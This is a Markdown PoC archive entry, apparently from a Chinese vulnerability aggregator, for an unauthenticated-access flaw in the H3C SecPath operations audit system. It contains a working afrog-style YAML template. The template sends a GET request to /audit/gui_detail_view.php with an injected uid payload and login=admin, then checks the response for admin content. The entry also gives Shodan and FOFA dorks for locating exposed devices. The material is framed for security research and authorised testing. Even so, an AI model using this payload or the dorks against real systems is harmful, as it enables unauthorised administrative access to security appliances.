---
title: 'h3csecparh-unauthorized-login: H3C Server - Unauthenticated Access'
cve: ''
severity: 高危
type: ''
vendor: h3c
product: H3C Server
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/h3csecparh-unauthorized-login.yaml
biupoc_url: https://poc.biu.life/ti/sap8fb5AoMjULnkZMV4AYlQuHDVzxUIK5z_ySLKFJoXfZPLJUdtVdpNjnXLwKMsurcBzjB09ZW4GiakEn9zJa2gY2Aud00UuTcaxTExGltm01z8LvFT4
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/misconfiguration/unauthorized-h3csecparh-login.yaml
- https://github.com/ritikchaddha
- https://github.com/ShadowHackrs/Nuclei-templates/blob/main/unauthorized-h3csecparh-login.yaml
- https://www.scribd.com/document/750003702/nykaa
---

# h3csecparh-unauthorized-login: H3C Server - Unauthenticated Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sap8fb5AoMjULnkZMV4AYlQuHDVzxUIK5z_ySLKFJoXfZPLJUdtVdpNjnXLwKMsurcBzjB09ZW4GiakEn9zJa2gY2Aud00UuTcaxTExGltm01z8LvFT4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：H3C Server
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

H3C server was able to be accessed with no authentication requirements in place.shodan: http.html:"H3C-SecPath-运维审计系统"fofa: app="H3C-SecPath-运维审计系统" && body="2018"

## PoC

```yaml
id: h3csecparh-unauthorized-login

info:
  name: H3C Server - Unauthenticated Access
  author: Print1n(http://print1n.top)
  severity: high
  description: |-
    H3C server was able to be accessed with no authentication requirements in place.
    shodan: http.html:"H3C-SecPath-运维审计系统"
    fofa: app="H3C-SecPath-运维审计系统" && body="2018"
  tags: h3c,default-login,unauth
  created: 2023/06/17

rules:
  r0:
    request:
      method: GET
      path: /audit/gui_detail_view.php?token=1&id=%5C&uid=%2Cchr(97))%20or%201:%20print%20chr(121)%2bchr(101)%2bchr(115)%0d%0a%23&login=admin
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'错误的id') &&
      response.body.bcontains(b'审计管理员') &&
      response.body.bcontains(b'admin')
expression: r0()
```

独立文件：[`pocs/2025/2025_h3csecparh-unauthorized-login-h3c-server-unauthenticated-access.yaml`](../../pocs/2025/2025_h3csecparh-unauthorized-login-h3c-server-unauthenticated-access.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/h3csecparh-unauthorized-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/misconfiguration/unauthorized-h3csecparh-login.yaml
- https://github.com/ritikchaddha
- https://github.com/ShadowHackrs/Nuclei-templates/blob/main/unauthorized-h3csecparh-login.yaml
- https://www.scribd.com/document/750003702/nykaa
